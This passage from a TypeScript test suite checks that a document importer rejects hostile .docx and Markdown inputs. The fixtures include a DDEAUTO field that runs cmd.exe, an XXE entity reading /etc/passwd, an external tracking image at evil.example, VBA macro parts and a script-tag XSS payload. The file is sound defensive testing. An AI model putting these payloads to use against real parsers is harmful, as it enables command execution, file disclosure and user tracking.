          '<w:p><w:r><w:drawing><a:blip r:link="rIdStyles"/></w:drawing></w:r></w:p>',
      })
      await expect(importDocument(linkedBlipFile)).rejects.toThrow(/外部链接图片/)

      // 4. Dangerous Word field DDEAUTO / INCLUDEPICTURE
      const ddeFieldFile = buildDocxFile({
        documentBodyXml:
          '<w:p><w:r><w:instrText>DDEAUTO cmd.exe "/c calc"</w:instrText></w:r></w:p>',
      })
      await expect(importDocument(ddeFieldFile)).rejects.toThrow(/域指令/)

      // 5. XXE <!DOCTYPE / <!ENTITY
      const baseEntries = await readZipEntriesFromBlob(
        buildDocxFile({ documentBodyXml: '<w:p><w:r><w:t>ok</w:t></w:r></w:p>' }),
      )
      const xxeEntries = {
        ...baseEntries,
        'word/document.xml': utf8Encode(
          '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p/></w:body></w:document>',
        ),
      }
      const xxeFile = new File([toArrayBuffer(zipSync(xxeEntries))], 'xxe.docx', {
        type: DOCX_MIME,
      })
      await expect(importDocument(xxeFile)).rejects.toThrow(/DOCTYPE|实体/)

      // 6. Markdown external image URL
      const extMd = new File(
        ['# 标题\n\n![远端图](https://evil.example/spy.png)'],
        'ext.md',
        { type: 'text/markdown' },
      )
      await expect(importDocument(extMd)).rejects.toThrow(/外部/)
    })

    it('拒绝宏脚本、VBA 工程、OLE 对象与 HTML 输入', async () => {
      // 1. vbaProject.bin inside .docx
      const vbaDocx = buildDocxFile({
        extraEntries: {
          'word/vbaProject.bin': new Uint8Array([1, 2, 3, 4]),
        },
        documentBodyXml: '<w:p><w:r><w:t>宏文档</w:t></w:r></w:p>',
      })
      await expect(importDocument(vbaDocx)).rejects.toThrow(/宏|脚本|危险/)

      // 2. .docm file
      const docmFile = new File([new Uint8Array([0x50, 0x4b, 0x03, 0x04])], 'macro.docm')
      await expect(importDocument(docmFile)).rejects.toThrow(/扩展名/)

      // 3. .html file & HTML content disguised as .txt / .md & altChunk inside DOCX
      const htmlFile = new File(['<html><body>你好</body></html>'], 'page.html', {
        type: 'text/html',
      })
      await expect(importDocument(htmlFile)).rejects.toThrow(/HTML|类型|扩展名/i)

      const disguisedHtmlTxt = new File(
        ['<!DOCTYPE html><html><body>伪装文本</body></html>'],
        'fake.txt',
        { type: 'text/plain' },
      )
      await expect(importDocument(disguisedHtmlTxt)).rejects.toThrow(/HTML/)

      const scriptMd = new File(
        ['# 标题\n<script>alert(1)</script>'],
        'xss.md',
        { type: 'text/markdown' },
      )
      await expect(importDocument(scriptMd)).rejects.toThrow(/脚本|HTML/)

      const altChunkDocx = buildDocxFile({
        documentBodyXml: '<w:altChunk r:id="rIdStyles"/>',
      })
      await expect(importDocument(altChunkDocx)).rejects.toThrow(/altChunk|嵌入/)
    })

    it('拒绝损坏的 ZIP、畸形未闭合 XML 以及篡改的 originalDocx', async () => {
      const fakeDocx = new File(['not a zip archive at all'], 'broken.docx', {
        type: DOCX_MIME,
      })
      await expect(importDocument(fakeDocx)).rejects.toThrow(/ZIP|无效/)

      const baseEntries = await readZipEntriesFromBlob(
        buildDocxFile({ documentBodyXml: '<w:p><w:r><w:t>ok</w:t></w:r></w:p>' }),
      )
      const brokenXmlZip = zipSync({
        ...baseEntries,
        'word/document.xml': utf8Encode(
          '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>未闭合</w:body></w:document>',
        ),
      })
      const brokenXmlFile = new File([toArrayBuffer(brokenXmlZip)], 'malformed.docx', {
        type: DOCX_MIME,
      })
      await expect(importDocument(brokenXmlFile)).rejects.toThrow()

      const badContent: DocContent = {
        blocks: [{ id: 'b-1', kind: 'paragraph', text: '正文' }],
        comments: [],
        suggestions: [],
        originalDocx: 'data:application/octet-stream;base64,AAAA',
      }
      expect(() => exportDocument(badContent, false)).toThrow(/Base64/)
    })
  })
})
